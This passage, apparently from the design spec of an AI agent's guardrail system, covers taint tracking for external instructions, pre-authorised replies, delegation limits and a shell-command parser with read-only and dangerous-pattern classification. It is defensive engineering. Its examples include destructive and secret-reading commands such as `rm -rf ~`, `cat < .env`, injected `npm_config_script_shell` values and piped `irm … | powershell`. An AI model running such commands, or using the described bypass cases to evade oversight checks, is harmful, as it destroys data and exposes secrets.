| `knowledge_search` and knowledge auto-injection               | `external_knowledge`: 0 (default) → not offered, nothing injected; 1 → as for any run (snippets are untrusted content, R11)                                                                                                                                                                               | L13 §3.3       |
| `remember`, `forget_memory`                                   | offered when the agent's memory is on; every call asks (step 16, details flag `external`), in every mode; the entry is stored `tainted = 1`                                                                                                                                                               | L11 §5.2 3b    |
| `create_skill`, `revise_skill`                                | offered; every call asks (step 16, `skill.write`, details flag `external`), in every mode; an approved skill or version is stored tainted                                                                                                                                                                 | L12 §3.3, §5.5 |
| skills index, `skill_search`, `load_skill`, `read_skill_file` | the agent's own skills (scope `agent`) only; library and global skills are not listed and `load_skill` of one fails `skill.not_available`; an owner who wants such a run to use a library skill copies it to the agent (`skills.copy`), which the `audience = anyone` dialog says next to the folder note | L12 §3.3       |
| reads through the delivering account                          | asks on every call (step 24, `external_read`)                                                                                                                                                                                                                                                             | this section   |

**CLI runtimes** (core5#5; review 06: sessions #3, guardrails #2, core-runtimes-tools #2). The
restrictions above hold as far as the session's L05 §5.9 column enforces them. For an
external-instruction run on a CLI runtime, L05 sets the CLI session's `cwd` and the only root it
passes to the CLI to `<outputDir>/external/<cnv_id>/`, the `koda` bridge offers only the tools this
section leaves, no project instruction file is placed there and only the agent's own skills are
materialised into it (L07 §5.11). Where the column's `approval`, `scope` or `denylist` row is `A`
or `N` for that runtime and execution target (the row's single letter as L05 reduces a cell, the
mediation-`none` variant included), the CLI can read beyond that folder with its own tools, so:

1. The dialog that sets `audience = anyone` (L10 §5.5), and the agent editor while `audience =
anyone`, read `guardrails.enforcement { agentId, hostId? }.external` and list those rows with
   the existing sentences `runtime.guarantee.<key>.<letter>`; for such a runtime the dialog does not
   show "It never sees your memory, knowledge or files" (§9 item 4) but the listed rows.
2. An external event is run on such a session only when the agent holds the **external-runtime
   acknowledgement** for that runtime and target: the statement `agents.external_runtime_scope_risk
{ runtime, target }` accepted at `local-desktop`, stored in the agent's covered column
   `external_runtime_acks` (L10 §2; `perm_mac`, like `external_memory`; reset by `import.sanitize`;
   any widening of it is local-only, §3.2). It covers when its `runtime` and target equal the
   session's and, for every listed row, it holds that row with a letter at or above the session's
   (L05 §2.5 coverage order). A `full-access` acknowledgement (L05 §5.15) never counts for it, nor
   the reverse.
3. Without a covering acknowledgement the event is not run: it is dropped and recorded as for
   `only-me` (L18 drop reason `audience`), with one inbox item naming the agent and the runtime that
   opens the dialog (L18 §4.2 `skipped (audience)` for an automation run, §5.14 rule 2 for a bridge
   message; no L06 run is created; inbox variant `external-runtime`, L25 §5.2). A native session, and a CLI session whose three rows are `M` or `O`, need no
   acknowledgement.

The effective-mode cap of an external run is unchanged (`ask`; `plan` with mediation `none`, §5.1).

With the defaults, on the native runtime and on runtimes whose `approval`, `scope` and `denylist`
rows are `M` or `O`, this makes "It never sees your private data" true; on any other runtime the
owner has accepted the listed rows (above). Koda has no hosted share links; "anyone" means anyone
who can message the agent through a connected app.

Principals map to sources as: `local-desktop` and `device:*` → `owner`; `system` firing an
automation/routine → `owner`; `system` delivering a chat-bridge message (Telegram, Discord,
WhatsApp; L18 §5.14) → `owner` when the sender's pairing is an owner pairing, `external` otherwise
(R80, work4#6). Each sender has its own conversation (`external_thread_key =
<acc_id>:<chat_id>:<external_user_id>`, L06 §5.3 rule 8), so an owner pairing and another sender
never share a session, also in a group chat; the surrounding thread a run sees is the visible
messages only (Discord's channel history, or for Telegram and WhatsApp the bridge's own
`bridge_chat_buffer`, L18 §5.14 rule 3), delimited as untrusted and tainting the run. `@Agent` text in a bridge message is plain text, never a
mention (L06 §5.3 rule 6 does not parse it); `agent:*` → `agent`;
`webhook:*` → `owner` (payload is data, tainted) unless the automation marks the payload as the
request → `external`. `host:*` relays the original principal.

#### 5.6.2 Delegation and channels

| Action                                     | Allowed targets                                                                                                                                                                    |
| ------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `channel_assign` / `channel_transfer`      | members of the channel. Membership the user created, or said yes to (L19 §3.5), is the consent, whatever the target's `audience`.                                                  |
| `delegate` with `agent_id`                 | members of the current conversation, or agents named with `@Agent` in the instruction of the automation or routine the run belongs to. Any other agent → deny `audience` (step 2). |
| `delegate` without `agent_id`              | an anonymous worker of the caller's own agent (L19)                                                                                                                                |
| @mention of a non-member agent by an agent | the target's `audience` must accept `agent`                                                                                                                                        |

A worker or delegated run uses the **target's** grants, folders and accounts, with: effective mode
= `min(caller's effective mode, target's mode)` (R57); a model named by `delegate { model }` only if
it is reachable without crossing (L04 `allowCrossing`), else the call is refused (R57; L19 §5.3
owns the error); taint state inherited from the caller (at least);
`instruction_source = agent`; `unattended` inherited from the root run; and step 24: any call
through an integration grant that the calling run's agent does not hold asks (`grant_borrowed`),
reads included, so an agent without Slack cannot read Slack through another agent. Nesting depth and
fan-out are L19 §5.3's limits.

#### 5.6.3 Tasks created or assigned by agents

L17 §5.13 is the single definition of task provenance (`origin_source`, `origin_tainted`,
`origin_mode_cap`, `chain_depth`, `origin_root_run_id`) and of depth; this section keeps only the
policy (work3#1):

1. A task an agent created or assigned never starts a run by itself (L17 §4.3). The lead's routing
   run may only assign the task it routes; it never creates or starts other tasks (R55, L17 §5.2).
2. The only system start of a task run is the lead's routing assignment. A run so started on a task
   with `origin_source = agent` has `instruction_source = agent`, starts tainted when
   `origin_tainted = 1` (§4.3), is capped at `origin_mode_cap` (§5.1) and inherits `unattended`
   from the origin root run. A task imported by a `system` sync (L17 §5.13, work4#13) has no origin
   root run: its routing start runs as the user in `routing_principal` (attended as that
   principal), tainted, with the assignee's mode capped at `auto-edit`. Inbound sync of a link sets
   `origin_tainted = 1` and `origin_mode_cap` = min(current, `auto-edit`); it never lowers
   `chain_depth` nor widens `origin_mode_cap` (L17 §5.13's table). **Provenance is monotonic** (work5#2): no write by an agent or
   by sync ever clears taint, widens the cap or lowers the depth of a task. An agent run R's
   `task_create`, `task_update` or reassignment sets `origin_tainted` = max(current, R's taint),
   `origin_mode_cap` = min(current when set, R's effective mode) and `chain_depth` = max(current,
   depth(R) + 1) (L17 §5.13 owns the columns).
3. Such a system start is refused when the task's `chain_depth` > setting `guardrails.tasks.maxChainDepth`
   (2, range 1–3) or when `origin_root_run_id` already caused
   setting `guardrails.tasks.maxSystemStartsPerRootRun` (5, range 0–20) system-started task runs; the task
   goes to needs-you with `waitingReason = 'chain_limit'` (L17).
4. A run a person starts from the task (`local-desktop` or `device:*`) has `instruction_source =
owner` and the assignee's mode with §5.1's device cap applied, but still starts tainted when
   `origin_tainted = 1`, because the task text was written by a model. On an imported task it is
   also capped at `auto-edit` (L17 §5.13, AC 73, R4227).

R794. The registry supplies a synchronous recheck of the call's original
arguments, active account, effective grant and live classes for each decision.
An unavailable account denies the call. A retry needs the same facts. Mark a
reply only from verified delivery and run records, including exact URL and
attachment provenance and both reply counters. See
[ADR 0068](../../adr/0068-integration-decisions.md).

A Bitbucket merge needs a fresh decision for the selected revision (R3034).
Display its method and full head alongside the risk that a new push could
change what the provider merges. Keep the warning on the compact card and
wrap the complete target on narrow transcripts (R3041). A Retry that
lacks in-memory facts carries the original warning. The current policy
can still deny the call. A new decision creates no reusable permission.

A native forge definition supplies its signed integration policy on the
first call and every later decision. If there is already a recorded call,
require the same account, tool, session, agent and run (R3035). A later
dispatch must still match the sealed operation.

#### 5.6.4 Reply in place

The policy reads the conversation ID from the run or session itself. External file scope
uses this ID even for a tool that declares no files. A missing binding fails closed (R1650).

External-instruction runs and webhook/event runs start tainted, so every `send` would ask (step 14).
A **reply in place** is a pre-authorised send (§5.2 step 10a) when all hold:

- the tool is the delivering account's reply tool (catalogue flag `replyTool`, L16) on the same
  account that delivered the instruction or event; a chat bridge's file send is that account's
  reply tool, class `send` (L18 §5.14);
- the target is the same thread, channel or direct conversation, or the same sender;
- every URL in the text appeared verbatim in the delivered message (exact URLs only; no host
  exemption, core3#6);
- every attachment is an artifact or file this same run created (written by the run under its
  output folder — for an external-instruction run `<outputDir>/external/<cnv_id>/`, §5.6.1 —
  recorded in its `tool_calls`); any other file makes the call ask as usual — with an
  owner pairing a normal approval, for an external sender an approval the owner answers (R80,
  work4#7);
- at most 10 replies per run and 60 per agent per hour (fixed).

At dispatch, recheck the limits without counting the reservation just
recorded for this step in this run. Include that reservation for every
other call, even before the first dispatch finishes (R2164).

R1652. For bridge replies the policy matches the single engine receipt to the exact run,
current session, hidden conversation, input message, active agent and connected account.
Use the original message alone for URL comparison. The chat buffer, search results, another
turn and the account selector confer no authority. Only the reviewed reply argument shapes
with one destination qualify. A second target, unknown field, ambiguous link or unverified
attachment leaves the usual approvals in force. Identify an attachment by artifact ID or
exact path. Require an in-scope current version by this run and its completed file tool call.
The sender must revalidate identity and content before opening the bytes. Count committed
pre-authorisations across tools and accounts, including in-flight sends, using the audit
timestamp for the rolling hour. Automation deliveries without account provenance do not qualify.

For an allowed pre-authorised send, record first use of the send class and the recipient hash
in the same transaction as the decision. A dry evaluation, ask or denial establishes neither (R1651).

Step 12 (`ask_first`) still applies unless the grant's `reply_in_place = 1` (§5.4; core4#4).
Replies beyond that, to anyone else, or with other files ask as usual. Pre-authorised recipients
for other sends are automation recipient rules (§5.14), with the tainted-content condition of §5.2
step 10a.

#### 5.6.5 MCP App frames

A tool call from an MCP App frame (`mcp.appToolCall`, L15) is decided as a call of the run whose
message renders the frame, with that session's taint state and with `instruction_source =
external` for this call: any class outside `{read, network}` asks with Allow once / Deny, whatever
the mode or rules.

R1381. A frame action uses a separate step of the producing run. Its approval
blocks only the action, even when that run has already completed. Keep the
original run state, attribute the call to the agent, and disable approval replay
after the frame is invalidated. A denial takes precedence over every request
for confirmation, including an integration reply-in-place exception.

### 5.7 User rules

#### 5.7.1 Matchers

| Kind           | JSON                                                       | Applies to                                                           |
| -------------- | ---------------------------------------------------------- | -------------------------------------------------------------------- |
| `command`      | `{ kind, program, args: string[], rest: 'any' \| 'none' }` | `shell` (each simple command)                                        |
| `path`         | `{ kind, glob, access: 'read' \| 'write' \| 'delete' }`    | file tools, read-only shell path args                                |
| `literal_path` | `{ kind, path, scope: 'directory' \| 'file', access }`     | Same access choices as `path`. No wildcard expansion.                |
| `host`         | `{ kind, host }` (exact, or `*.example.com`)               | `web_fetch`, `browser_open`, block resolution, sandbox egress        |
| `recipient`    | `{ kind, integrationId, accountId, target }`               | `send` tools of that integration                                     |
| `tool`         | `{ kind }` + `tool_name`                                   | one tool, any arguments; refused for `shell` and dynamic-class tools |

Ask wins: any matching `ask` rule asks, whatever allow rules say. Rules scoped to an agent, an
automation and global rules are evaluated together; an automation-scoped rule applies only to runs
of its automation. A call is allowed by rules only when every kind of target it has (its command,
paths, URLs, recipient) is covered by a matching allow rule, or a `tool` rule covers it whole. `rule.too_broad` refuses: host `*`, path globs
covering `/`, `~`, or a drive root, and `command` rules with `rest: 'any'` for a program in
`WRAPPERS` (§5.7.2).

At step 12 the native `postgres__execute` with effective class `delete` also asks
(`sql_write_review`). One answer covers a single call, even under full access or with an
existing tool rule. A prior denial still wins. L16 catalogue risk raises apply after parsing.

"Always allow" proposes the narrowest rule: `command` → program + first positional argument with
`rest: 'any'` (`npm test …`). A wrapper, a code runner or a leading option such as
`--prefix` gets the complete argv with `rest: 'none'`. For a manually edited grant a literal
Python or Node script in the first argument (`python3 manage.py`, `node src/check.js`) may pin
the program and let literal script arguments vary. An interpreter by itself, an option or code
string never grants that latitude; file write → `path` glob of the target's
directory (`dir/**`), with `access: 'write'`; a delete → the same directory scope with
`access: 'delete'`. A grant applies only to its exact access. A pre-existing request to ask
on writes also asks on deletes, and an explicit delete request asks only on deletes. If different
directories or different modifying operations are involved, one proposal cannot cover them.
Bulk deletion still asks under step 20. A sensitive-file read (step 18) → `path` glob of that file
with `access: 'read'`; send → `recipient`; sandbox egress → `host` scoped to the agent (the only
store of an "Always allow" on an `egress` approval: a `guardrail_rules` row with the normal
lifecycle — `pending_confirmation` from a device, §5.8.3; applied as `allow-once` with `ruleCreated:
false` while the vault is not `unlocked`, §5.8.2 item 5; §5.11 reads it); other tools → `tool`. The
proposal is shown on the card and editable from Settings. A file or directory name containing
`*`, `?` or a literal POSIX backslash uses a `literal_path` grant. A file grant compares only the
named file. A directory grant covers that directory and its descendants, using the same root
restrictions and access checks. Existing globs retain their pattern syntax (R175).

#### 5.7.2 Command parsing (never substrings)

The `guardrails/argv` parser reads a **positive grammar** (adv-m3 round 2 N2, N5, N6, N10): a line
is readable only when every character and construct belongs to it, and anything else makes the
whole line **opaque**; it does not enumerate dangerous constructs. The POSIX grammar: printable
ASCII outside quotes (a non-ASCII character only inside quotes, and never a Unicode separator,
format or control character there); plain words; single-quoted strings; double-quoted strings with
the escapes bash honours there; `\x` escapes (not at the end of the line); the plain parameters
`$NAME`, `${NAME}`, `${#NAME}` and the special parameters; leading `NAME=value` and `NAME+=value`
assignments; the operators `;`, `&&`, `||` and `|`; the redirections `<`, `>`, `>>`, `>|`, `2>`,
`2>>`, `&>`, `&>>`, `2>&1` and `>&2`; and a trailing `#` comment (`~` is accepted but never
literal). Outside it, hence opaque: any control character (CR, newline and tab included), brace
expansion, `&`, `|&`, here-documents and here-strings, `<>`, `<&`, `>&word`, any other descriptor,
command, arithmetic and process substitution, ANSI-C and locale quoting, a parameter expansion
with an operator, subshells, groups and function definitions, `eval`, `exec`, `source`, `.`, a
variable or glob in program position, an assignment to `PATH LD_* DYLD_* NODE_OPTIONS NODE_PATH
PYTHON* BASH_ENV ENV PROMPT_COMMAND IFS GIT_* HOME SHELL ZDOTDIR PERL5OPT PERL5LIB PERLLIB RUBYOPT
RUBYLIB JAVA_TOOL_OPTIONS _JAVA_OPTIONS JDK_JAVA_OPTIONS npm_config_* NPM_CONFIG_* *_PROXY`, and,
per simple command (`argv/grammar.ts`): a state-changing builtin (`cd pushd popd trap alias unalias
export declare typeset local readonly set shopt unset enable hash let read readarray mapfile
getopts shift fc bind complete compgen compopt ulimit umask history disown`); a non-literal word
(variable, glob, `~`) as an argument of any program outside the read-only table of §5.7.3, or as
a redirection target; a shell name in an argument position (`strace bash …`); and a program that
runs code it is handed: the shell family (`sh bash rbash zsh dash ksh mksh oksh csh tcsh ash yash
posh fish pwsh powershell cmd su script`) with any argument or reading its stdin, `env` with a
program, `xargs`, `watch`, `find -exec`/`-execdir`/`-ok`/`-okdir`, `npx bunx pnpx dlx uvx`, `npm
exec|x|create|init`, `pnpm`/`yarn` `exec|dlx|create`, `bun x|exec|create`, `deno eval|repl`, `pipx
run`, `uv run|tool`, `poetry run`, `bundle exec`, `make --eval`, `git -c`/`--config-env`/
`--exec-path`, `sudo -s`/`-i`, an interpreter with a code option (`-c -e -E -p -r -x -i --eval
--print --require --import --loader --command`) or reading its program from stdin, and `awk`
without `-f`. Both OS parsers treat package runners (including `npm`, `yarn`, `cargo`,
`go`, `pip`) as exact commands when they select code. A test invocation such as `npm test`
may still accept a tail of literal arguments, except for options that redirect the script or
the package root. **Opaque means ask, never deny**: an opaque line matches no allow rule (one exception
below), is never read-only, is never exempt from step 22, and asks in every mode below
`full-access`; the user can still allow it once, so no command becomes impossible. Opaque does not
mean destructive (R5842): agents write `cd app && npm test`, loops and here-documents all day, and a
person who chose Full access said that these run. What step 21 finds in such a line is in §5.7.4. A property test runs generated lines of the grammar through real bash and
compares the argv (`argv/bash-property.test.ts`, Linux). Variables the call sets out of band
(`shell { env }`, L08 §5.10) are read exactly like leading assignments of every command of the line
(no allow rule, never read-only; a listed name makes the line opaque), and the call's `cwd` is the
working directory relative operands resolve against; a `cwd` outside the read roots makes the call
a read outside them. Every name-based check
(opacity, unwrapping, `ask` rules, §5.7.4, publish, `too_broad`) reads the program's **basename**
(`/usr/bin/env sh -c` is `env` then `sh -c`; `C:\Windows\System32\cmd.exe` is `cmd`); allow
rules match the program as written (below), and a path-qualified program is never read-only. Lines for a `win32` target are parsed by the PowerShell tokenizer below, never by the
POSIX one.

**PowerShell lines** (`win32` targets; core4#18). The tokenizer follows the PowerShell grammar's
command-argument mode for a single pipeline-free command: words are separated by whitespace;
single-quoted strings are literal with `''` as an embedded quote; double-quoted strings are literal
only when they contain no `` ` `` and no `$` (otherwise the line is opaque), with `""` as an embedded
quote. A line is **opaque** if, outside a literal string, it contains any of ``; | & $ ( ) @ { } ` ``,
any control character (newline, carriage return and tab included) anywhere, any non-ASCII
character outside a string and a Unicode separator, format or control character inside one
(PowerShell also splits words on Unicode whitespace; adv-m3 round 2 N10), a parameter with an
attached value (`-Recurse:1`, `-Path:C:\x`), `>`, `<`, `#`, `,`, a typographic quote (`‘ ’ ‚ ‛ “ ” „`, which
PowerShell also reads as quotes, inside a string or not), the token `--%`, or a parameter token that is a
case-insensitive prefix of `-EncodedCommand` of length ≥ 2 (`-e`, `-en`, `-enc`, …, also with `/`;
an en dash, em dash or horizontal bar is non-ASCII, so such a line is opaque),
or if its command word is not a literal name or path or is a command-string wrapper (below). An
unquoted `~` at the start of a word and a word with an unquoted `*`, `?` or `[` are **not literal**:
the command that gets them reads the home folder and every match (R5700). A rule still compares
such a word, character by character, because PowerShell hands it on as written: `dir *.ts` in a rule
matches the line `dir *.ts` and nothing else. Program matching on `win32` is
case-insensitive, strips one trailing `.exe`, `.cmd`, `.bat` or `.ps1`, and resolves the fixed
built-in alias table (compiled in, pinned from the default aliases of Windows PowerShell 5.1 and
PowerShell 7: e.g. `ri rm rmdir del erase rd` → `Remove-Item`, `iex` → `Invoke-Expression`, `iwr
curl wget` → `Invoke-WebRequest`, `mi mv move` → `Move-Item`, `ci cp copy` → `Copy-Item`, `sc` →
`Set-Content`, `ls dir gci` → `Get-ChildItem`, `cat gc type` → `Get-Content`) on both the line and
the rule before comparing. Only registered aliases and parameter sets participate. A full-argv
allow rule always compares the arguments literally, including case. This preserves opaque script
contents. For ask rules, parameter names are compared case-insensitively and by unique prefix
against the cmdlet's known parameters where the alias table lists them (`-r` → `-Recurse`, `-fo` →
`-Force`), otherwise literally. The POSIX read-only table (§5.7.3) does not apply to PowerShell
lines: they are always `execute`.

**A line in the shell of a CLI (R5843).** Codex sends each command as the argument of the person's login
shell, `/bin/zsh -lc 'npm test'` (read in its source, rust-v0.180.0, 2027-01-02). Such a line **is** the
line inside (`argv/peel.ts`): rules, step 21, the proposal of "Always allow" and the card read `npm
test`, and the same command matches the rule again. It holds for `sh`, `bash`, `zsh`, `dash` and `ksh`,
by name or in `/bin`, `/usr/bin`, `/usr/local/bin` and `/opt/homebrew/bin`, with `-c`, `-lc` or `-l -c`,
and on Windows for `powershell` and `pwsh` with `-Command` after `-NoLogo` or `-NoProfile`, when the
text is literal and the shell has nothing else: no other option, argument, assignment or redirection.
`-i` is not among them, because an interactive shell reads aliases. An `ask` rule is compared with the
outer line too, and an allow rule saved with the whole line before this still matches it. The line
inside is never classified `read` by §5.7.3, since its shell reads the profile of the person first.

**Wrappers (core5#4).** One compiled list, `WRAPPERS` (`core/guardrails/argv/wrappers.ts`), used for
three things and nowhere else:

| Group                   | Programs (after §5.7.2 normalisation; `win32` aliases resolved)                                                                                                                                                                                                                                                                                                                                                                                                         | Use                                                                                                                                                                                                                                                                                                                                                                            |
| ----------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| command-string wrappers | `sh bash zsh fish` with `-c`; `cmd` with `/c` or `/k`; `powershell pwsh` with `-Command`, `-c` or `-File` (any unique prefix, also with `/`); `wsl` with `-e`, `--exec` or `--`; `Invoke-Expression` (`iex`), `Invoke-Command` (`icm`), `Start-Process` (`saps`, `start` on `win32`)                                                                                                                                                                                    | the line is **opaque** (above), and `too_broad`                                                                                                                                                                                                                                                                                                                                |
| unwrapping wrappers     | `sudo doas env xargs nice nohup timeout time watch command builtin setsid stdbuf ionice chrt flock busybox` (POSIX; `busybox` with its applet name as the inner program, so `busybox sh -c …` is opaque); `find` with `-exec`, `-execdir`, `-ok` or `-okdir` (the inner command runs from the option to `;` or `+`), and `find … -delete` counts as a recursive delete of its start paths (step 20, §5.7.4); `forfiles` (`win32`)                                       | the wrapper's own options are skipped with its compiled option table (which options take a value) and the rest is re-parsed as the **inner command**; `ask` rules, step 20 and the §5.7.4 table are matched against the inner command as well as the line; where the inner command cannot be located (an unknown option, a command string) the line is opaque; and `too_broad` |
| other wrappers          | `npx bunx pnpm pnpx dlx uvx python node perl ruby deno bun git ssh docker kubectl make` (each can run a command it is given or one a file names: `ssh host <cmd>`, `docker exec`, `kubectl exec`, a `Makefile` recipe), and interpreters matched by pattern: `python*`, `pypy*`, `nodejs`, `perl*`, `ruby*`, `php*`, `lua*`, `luajit`, `awk gawk mawk nawk`, `osascript`, `tclsh*`, `wish*`, `rscript`, `julia`, `jshell`, `groovy`, `ghci`, `runghc`, `ts-node`, `tsx` | `too_broad` only; matched as written                                                                                                                                                                                                                                                                                                                                           |

Allow rules are unchanged: every simple command must match an allow rule as written, so `timeout 60
npm test` needs a rule for `timeout` itself. An `ask` rule also matches an opaque line that contains
its `program` as a word (after alias resolution), as the §5.7.4 table does, so `bash -c "git push"`
still asks under an `ask` rule for `git push`.

Matching: `argv[0]` must equal the rule's `program` (a bare name matches only bare names; a path
matches only that exact realpath; on `win32` after the case, extension and alias normalisation
below); `argv[1..n]` must equal `args` token by token, each a literal word; `rest` decides
whether more tokens may follow, and no word of a matched command may be opaque. An `ask` rule
compares basenames, so `/usr/bin/git push` meets an `ask` rule for `git push`. A simple command with **any** leading `NAME=value` assignment
matches no allow rule (`ask` rules, step 20 and §5.7.4 still match it): no name list can be complete
(`MAKEFLAGS`, `RUBYOPT`, `JAVA_TOOL_OPTIONS`, `npm_config_script_shell`, `RUSTC_WRAPPER`, `PAGER`,
…), so the list above decides only opacity. One exception to opacity for allow rules (so the
full-argv proposal of §5.7.1 can match): a line that is opaque **only** because it is a single
top-level command that runs code it is handed, with every word literal (`cmd /c dir`, `sh -c 'make
lint'`, `npx prettier --check .`, `python3 -c 'print(1)'`), with no assignment or redirection, is
allowed by a rule with `rest: 'none'` whose program and `args` equal its argv exactly; ask
rules and step 22 treat it as opaque as before, and step 21 judges it by its parsed `sh -c` string,
its unwrapped inner commands, or else the words of its arguments (so the exact rule can be offered
and match).
Otherwise a line is allowed by rules only if it is not opaque,
**every** simple command matches an allow rule, no ask rule matches any of them or their inner
commands, every output redirection target is inside write roots and outside every `.git`
directory, and every input redirection target (`<`) is inside read roots and passes the denylist
(it is a path argument, checked like `read_file`). So `npm test; rm -rf ~` never matches `npm test`
and `npm_config_script_shell=/tmp/x npm test` never matches an allow rule for `npm test`.

#### 5.7.3 Read-only command classification

When the sandbox (§5.10) is active, a non-opaque line with no output redirection (other than to
`/dev/null`) whose every simple command is in this table is classified `read` instead of `execute`;
its path arguments, **including every input redirection target** (`cat < .env`), are checked
against read roots and the denylist like `read_file`, and a sensitive-pattern target carries
`sensitive_file` (step 18). Any other redirection (here-strings, descriptor duplication other than
`2>&1`, `<>`) keeps the line `execute`. A line is
eligible only if **every argument is a literal** after quote removal: no `$` (variable or
arithmetic), backtick, `~` at the start of a word, `{` or `}`, and no glob character (`*`, `?`,
`[`) except through the glob rule below (core3#14). So `cat "$PWD/.env"`, `cat ${HOME}/p/.env`,
`cat ~/p/.env` and `cat .{env,}` stay `execute`. Operands are folded (`..`) and realpathed before
the root, denylist and pattern checks (a committed `docs/readme.txt -> ../.env` is `.env`); a
glob's base directory is a read target as well as a scan root (adv-m3 guardrails #8).

**Options are a positive list** (`argv/readonly-options.ts`, R5703). Each program has the options that
are known to only read, GNU and BSD together, with the ones that take a value and the ones whose
value is a file. A file that an option names is a read target (`jq --from-file .env`, `grep -f`, `rg
--ignore-file`, `--slurpfile`, `diff --from-file`), attached or as the next word. A beginning of a
long option counts where the program takes it. **A line with an option that is not in the list is
`execute`**, so what writes, runs a program, follows links out of the searched folder or takes the
names of its files from a file is left out by default. If only an unknown option keeps a line from
being `read`, a sensitive file among its reads still carries `sensitive_file`, so an odd option is no
way around step 18 in `full-access`.

| Program                                               | Left out of the list, among others                                                         |
| ----------------------------------------------------- | ------------------------------------------------------------------------------------------ |
| `pwd which basename dirname echo printf uname whoami` | (they open no file, so every option is allowed)                                            |
| `ls cat head stat df realpath cmp sha256sum md5sum`   | –                                                                                          |
| `wc du`                                               | `--files0-from`                                                                            |
| `diff`                                                | `-l` (it runs `pr`)                                                                        |
| `tail`                                                | `-f`, `-F`, `--follow`                                                                     |
| `sort`                                                | `-o`, `-T`, `--output`, `--compress-program`, `--files0-from`, `--random-source`           |
| `uniq`                                                | (a second operand or a glob keeps the line `execute`: the second name is the output file)  |
| `tree`                                                | `-o`, `-R`, `--fromfile`, `--hintro`, `--houtro`                                           |
| `date`                                                | `-s`, `--set`, `-f`, `--file`                                                              |
| `file`                                                | `-C`, `--compile`, `-m`, `--magic-file`, `-f`, `--files-from`, `-z`                        |
| `grep`                                                | –                                                                                          |
| `rg`                                                  | `--pre`, `--pre-glob`, `--hostname-bin`, `-z`, `-L`, `--follow`                            |
| `find`                                                | `-exec -execdir -ok -okdir -delete -fprint -fprint0 -fprintf -fls -files0-from -L -follow` |
| `jq`                                                  | `-L`; `--rawfile` and `--slurpfile` outside read roots                                     |

`git` is not in the table: agents read repository state through the hardened git tools (L08
§5.12); `git` in a shell line is `execute`.

**Glob rule.** A content reader (`cat head tail grep rg wc sha256sum md5sum cmp diff uniq sort jq file`)
with a glob operand, and one that walks folders, is classified `read` only if no sensitive-pattern
file (step 18 list) exists under **each** folder it is given (checked with the lister, at most 10,000
entries; over the cap → `execute`). `rg` always walks (but gives only names with `--files`), `diff`
always reads both folders, and `grep` walks with `-r`, `-R` or `--directories=recurse`; without an
operand they walk the working directory. If a sensitive file exists, the line carries reason
`sensitive_file` (step 18). A link to a sensitive file counts where the reader opens it: behind a
glob, for `diff` and for `grep -R`, and for the last two a link to a folder elsewhere makes the line
`execute`. So does a name that begins with `-` behind a glob, because the program takes it for an
option. A folder on a host cannot be scanned at once, so such a line is `execute` there; `cat file`
and `grep x file` stay `read` (R5703). What is below `node_modules` and `.git` counts for a wildcard
that leads there and for a reader that follows links, because a package of the project may be a link
there. A plain walk (`grep -r`) gives the text of installed packages without a card (R5743).

Without an active sandbox every shell command is `execute`. Check confinement
for the operation being approved (R3270). A working native launcher cannot
downgrade an external CLI's own commands to reads. It also cannot stand
in for the target acknowledgement at step 22 for those calls. Step 9 still
refuses a command on a target missing its required sandbox unless the target's
switch permits it. Koda tools called over the bridge use their own executor.

#### 5.7.4 Dangerous patterns (step 21)

Matched after the parsing and alias resolution of §5.7.2 (so `GIT.EXE push --force` and `ri -r -fo
C:\x` match), against every simple command, every inner command of an unwrapping wrapper
(`timeout 5 git push --force`, `sudo rm -rf /`, `command git push -f`) and every argument tail that
starts with one of the table's program names (`strace rm -rf ~`: an unknown program that runs its
arguments never hides one).

**In an opaque POSIX line** (`argv/opaque.ts`, R5842) each part is judged by itself. The line matches
the table when

- a part matches it, wherever it stands: after `;`, `&&` or a newline, in a loop, a condition, a group
  or a subshell, in the text of `sh -c`, and as a word inside `$(…)`, backticks and quotes that is
  followed by what makes it match. A `cd` before a part counts for its paths, and a folder that the
  line does not name counts as outside every root;
- it hides which program runs: a variable in program position, `eval`, `sh -c "$X"`, a shell or an
  interpreter that reads its program from a pipe, `sudo -s`, `git -c` with a key that holds a command,
  a wrapper whose inner command cannot be found;
- `rm`, `chmod` or `chown` gets something that the line does not name (`rm $F`, `rm -{r,f} x`), or an
  option is put into a variable first (`f=--force`);
- it is longer than the parser reads, or holds a NUL.

A lone exact-argv command (§5.7.2) matches when its parsed `sh -c` string matches, when an inner command
matches, or when the words of its arguments name a program of the table. **An opaque `win32` line**
(`argv/win-hidden.ts`) is judged by its text, because the PowerShell tokenizer reads one plain
command. It matches when

- it names a program of the table, also with the marks that PowerShell and `cmd` drop (``r`i``,
  `r^d`, `r"m"`), so `powershell -c "ri -r -fo C:\x"` and `cmd /c "del /s /q C:\x & curl …"` ask;
- its program is not a literal, or it runs what its words do not say: `& $x`, `.Invoke()`, a .NET
  method, `% Delete`, `iex`, an encoded command in any spelling that PowerShell takes, `bash -c "$X"`,
  `Start-Process $x`, `-Verb RunAs`;
- a part of it is a shell or an interpreter without a script, which reads its commands from a pipe
  (`irm … | powershell`, `… | sh`, `cmd < x`).

A line of one command that starts a shell or another program is read the same way. A word inside a
string is a word of the line here, so a commit message in such a line can make it ask.

A publish command adds class `publish` in every argument tail too, so `canPublish = false` denies `corepack pnpm publish` and
`python3 -m twine upload x`: the publisher's name (also `npm@10`, `npm-cli.js`) is followed by its
command, which may be shortened where the publisher takes that (`npm publ`, `gem pus`), and options
before it are skipped. The operands of a program of §5.7.3 are not run and do not count. An opaque
line whose words name both gets the class too (R5701). A release, a deploy and a push to the main
branch or of a tag get the class as the tools of Git and the code hosts give it, without a card for an
agent that may publish (R5742). A push that names no branch sends the one that is checked out, and
Koda reads it, the main branch of the remotes and the tags in the folder of the repository. On a host
it cannot, so such a push asks there, in full access too when the agent may not publish. The table is a list: a script of the project, a request with
`curl` and a program that is not in it are not known, and what they reach is what egress and the
sandbox leave open. A path operand that
is not a literal (`rm -rf "$DIR"`, `rm -rf *`) or is absent (`xargs rm -rf`) counts as outside write
roots. For `Remove-Item` quotes do not make `~` or a wildcard literal, because the cmdlet reads
them itself, and a path whose place its text does not give counts as outside too (`\Users`, `D:x`,
`\\server\share`, `HKCU:\Software`, `FileSystem::C:\`). Without `-Recurse` a wildcard is a delete in
the folder that holds it: outside the write roots it matches this table, inside step 20 counts that
